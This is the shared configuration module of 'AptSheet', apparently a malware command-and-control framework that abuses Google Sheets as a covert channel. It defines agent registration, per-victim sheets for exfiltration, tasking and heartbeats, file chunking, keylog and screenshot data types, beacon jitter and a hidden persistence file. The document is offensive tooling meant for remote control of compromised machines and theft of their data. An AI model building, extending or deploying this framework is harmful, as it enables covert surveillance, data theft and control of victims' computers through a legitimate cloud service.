"""
Shared configuration for AptSheet C2 framework
Infrastructure team (Matisse) manages these settings
"""
import os

# ==================== GOOGLE CLOUD CONFIGURATION ====================

# Master registration sheet where agents register
# Priority: 1. Environment variable, 2. Saved config file, 3. Default
def _load_master_sheet_id():
    """Load master sheet ID from env, config file, or default"""
    # Try environment variable first
    env_id = os.getenv('APTSHEET_MASTER_ID')
    if env_id:
        return env_id

    # Try config file
    try:
        import json
        from pathlib import Path
        config_file = Path(__file__).parent.parent / 'keys' / 'master_config.json'
        if config_file.exists():
            with open(config_file, 'r') as f:
                config = json.load(f)
                if config.get('master_sheet_id'):
                    return config['master_sheet_id']
    except:
        pass

    # Default (will be replaced on first C2 launch)
    return None

MASTER_SHEET_ID = _load_master_sheet_id()

def get_agent_sa_email():
    """Load agent service account email from config file or credentials"""
    try:
        import json
        from pathlib import Path
        config_file = Path(__file__).parent.parent / 'keys' / 'master_config.json'
        if config_file.exists():
            with open(config_file, 'r') as f:
                config = json.load(f)
                email = config.get('agent_sa_email')
                if email:
                    return email
    except:
        pass

    # Fallback: Try to extract from credentials file
    try:
        from common.utils import get_service_account_email
        return get_service_account_email(AGENT_CREDENTIALS)
    except:
        return None

def save_master_sheet_id(sheet_id: str, agent_sa_email: str = None):
    """
    Save master sheet ID and agent SA email to persistent config file

    This is called by the C2 server when it creates or initializes
    the master sheet. The ID is saved to keys/master_config.json
    and will be automatically loaded by agents and builders.

    Args:
        sheet_id: The master sheet ID to save
        agent_sa_email: Agent service account email (for auto-sharing)
    """
    import json
    from pathlib import Path
    from datetime import datetime

    config_file = Path(__file__).parent.parent / 'keys' / 'master_config.json'

    # Ensure keys/ directory exists
    config_file.parent.mkdir(parents=True, exist_ok=True)

    # Load existing config or create new
    config = {}
    if config_file.exists():
        try:
            with open(config_file, 'r') as f:
                config = json.load(f)
        except:
            pass

    # Update master sheet ID
    config['master_sheet_id'] = sheet_id
    config['updated_at'] = datetime.now().isoformat()

    # Save agent SA email if provided
    if agent_sa_email:
        config['agent_sa_email'] = agent_sa_email
        print(f"[+] Agent SA email saved: {agent_sa_email}")
    elif AGENT_CREDENTIALS:
        # Try to auto-detect from credentials file
        try:
            from common.utils import get_service_account_email
            agent_sa_email = get_service_account_email(AGENT_CREDENTIALS)
            config['agent_sa_email'] = agent_sa_email
            print(f"[+] Agent SA email auto-detected: {agent_sa_email}")
        except:
            print(f"[!] Warning: Could not detect agent SA email")

    # Save
    with open(config_file, 'w') as f:
        json.dump(config, f, indent=2)

    print(f"[+] Master sheet ID saved to: {config_file}")
    print(f"    Agents and builders will now use: {sheet_id}")

    # Update the global variable for current session
    global MASTER_SHEET_ID
    MASTER_SHEET_ID = sheet_id

# Service account credentials paths
AGENT_CREDENTIALS = os.getenv('APTSHEET_AGENT_CREDS', 'keys/agent_service_account.json')
C2_CREDENTIALS = os.getenv('APTSHEET_C2_CREDS', 'keys/c2_service_account.json')

# Google Sheets API scopes
# Note: Full 'drive' scope needed for service account to create new sheets
SCOPES = [
    'https://www.googleapis.com/auth/spreadsheets',
    'https://www.googleapis.com/auth/drive'  # Full Drive access to create sheets
]

# Domain-wide delegation - email to impersonate
# Service accounts have 0 GB Drive storage, so we create files in a user's Drive
# Set this to YOUR Gmail address to create sheets in your Drive (15 GB quota)
DELEGATED_USER_EMAIL = os.getenv('APTSHEET_USER_EMAIL', None)  # Set via env or update here

# ==================== SHEET STRUCTURE ====================

# Master registration sheet columns
# Note: SA_Email added for hybrid OAuth/SA architecture
MASTER_COLUMNS = [
    'Agent_ID',
    'SA_Email',        # Agent's service account email (for sheet sharing)
    'Sheet_ID',        # Assigned by C2 (initially empty/pending)
    'Hostname',
    'OS',
    'First_Seen',
    'Last_Beacon',
    'Status'           # pending, registered, active, etc.
]

# Per-agent sheet tabs
AGENT_TABS = {
    'EXFIL': 'Exfiltration',      # Agent → C2 data
    'TASKS': 'Tasks',              # C2 → Agent commands
    'HEARTBEAT': 'Heartbeat'       # Agent status updates
}

# Exfiltration tab columns
EXFIL_COLUMNS = [
    'Timestamp',
    'Session_ID',
    'Chunk_Index',
    'Total_Chunks',
    'Payload',
    'Type'
]

# Tasks tab columns
TASK_COLUMNS = [
    'Task_ID',
    'Command',
    'Args',
    'Status',
    'Created',
    'Updated',
    'Result'
]

# Heartbeat tab columns
HEARTBEAT_COLUMNS = [
    'Timestamp',
    'Status',
    'CPU_Percent',
    'Memory_Percent',
    'Network_Active'
]

# ==================== AGENT BEHAVIOR ====================

# Jitter configuration (seconds)
JITTER_MIN = 3.0
JITTER_MAX = 7.0

# Agent polling intervals (seconds)
TASK_POLL_INTERVAL = 30  # Increased from 10 to reduce API calls
HEARTBEAT_INTERVAL = 60

# File chunking
CHUNK_SIZE = 5000  # Characters per cell (Google Sheets limit is ~50k)

# Agent persistence
AGENT_STATE_FILE = '.aptsheet_state'  # Hidden file storing agent ID and sheet ID

# ==================== C2 SERVER BEHAVIOR ====================

# Master sheet polling interval (seconds)
MASTER_POLL_INTERVAL = 60  # Increased from 30 to reduce API calls

# Agent monitoring interval (seconds)
AGENT_MONITOR_INTERVAL = 45  # Increased from 15 to reduce API calls

# File reconstruction output
RECONSTRUCTED_DIR = 'reconstructed'

# C2 logging
LOG_FILE = 'c2_server.log'
LOG_LEVEL = 'INFO'

# ==================== DATA TYPES ====================

# Exfiltration data types
DATA_TYPES = {
    'FILE_CHUNK': 'file_chunk',
    'SCREENSHOT': 'screenshot',
    'KEYLOG': 'keylog',
    'COMMAND_OUTPUT': 'cmd_output'
}

# Task statuses
TASK_STATUS = {
    'PENDING': 'pending',
    'RUNNING': 'running',
    'COMPLETED': 'completed',
    'FAILED': 'failed'
}

# Agent statuses
AGENT_STATUS = {
    'ACTIVE': 'active',
    'DORMANT': 'dormant',
    'COMPROMISED': 'compromised',
    'OFFLINE': 'offline'
}

# ==================== API LIMITS ====================

# Google Sheets API quotas (per 100 seconds)
API_READ_QUOTA = 100
API_WRITE_QUOTA = 100

# Retry configuration
MAX_RETRIES = 3
RETRY_DELAY = 10  # seconds
